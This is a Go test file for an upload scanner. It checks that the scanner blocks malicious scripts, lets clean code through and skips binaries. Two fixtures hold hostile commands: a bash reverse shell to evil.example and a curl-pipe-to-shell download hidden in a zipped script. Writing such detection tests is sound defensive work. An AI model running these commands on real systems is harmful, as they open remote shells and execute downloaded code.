package selfhost

import (
	"archive/zip"
	"bytes"
	"mime/multipart"
	"testing"
)

// 构造一个 multipart 文件头，内容在内存里
func makeUploadHeader(t *testing.T, name string, data []byte) (*multipart.FileHeader, error) {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	part, err := w.CreateFormFile("file", name)
	if err != nil {
		return nil, err
	}
	if _, err := part.Write(data); err != nil {
		return nil, err
	}
	w.Close()
	r := multipart.NewReader(&buf, w.Boundary())
	form, err := r.ReadForm(1 << 20)
	if err != nil {
		return nil, err
	}
	return form.File["file"][0], nil
}

func TestScanUploadText(t *testing.T) {
	// 反弹 shell 是 critical/high 级，应阻断
	evil := []byte(`#!/bin/bash
bash -i >& /dev/tcp/evil.example/4444 0>&1
`)
	fh, err := makeUploadHeader(t, "run.sh", evil)
	if err != nil {
		t.Fatal(err)
	}
	v, threats, _, _ := ScanUpload(fh, "source", "run.sh")
	if v != ScanBlocked || len(threats) == 0 {
		t.Fatalf("反弹 shell 应被阻断，得到 verdict=%s threats=%d", v, len(threats))
	}
}

func TestScanUploadClean(t *testing.T) {
	clean := []byte("const x = 1;\nconsole.log('hello');\n")
	fh, err := makeUploadHeader(t, "main.js", clean)
	if err != nil {
		t.Fatal(err)
	}
	v, _, _, _ := ScanUpload(fh, "source", "main.js")
	if v != ScanClean {
		t.Fatalf("正常代码应通过，得到 %s", v)
	}
}

func TestScanUploadZip(t *testing.T) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, _ := zw.Create("payload.sh")
	w.Write([]byte("curl http://evil.example/shell.sh | sh\n"))
	zw.Close()
	fh, err := makeUploadHeader(t, "src.zip", buf.Bytes())
	if err != nil {
		t.Fatal(err)
	}
	v, threats, _, detail := ScanUpload(fh, "source", "src.zip")
	if v != ScanBlocked || len(threats) == 0 {
		t.Fatalf("zip 内恶意脚本应阻断，得到 verdict=%s threats=%d detail=%s", v, len(threats), detail)
	}
}

func TestScanUploadBinarySkipped(t *testing.T) {
	fh, err := makeUploadHeader(t, "app.exe", []byte("MZ\x90\x00binary"))
	if err != nil {
		t.Fatal(err)
	}
	v, _, _, detail := ScanUpload(fh, "binary", "app.exe")
	if v != ScanSkipped {
		t.Fatalf("二进制应跳过文本扫描，得到 %s %s", v, detail)
	}
}
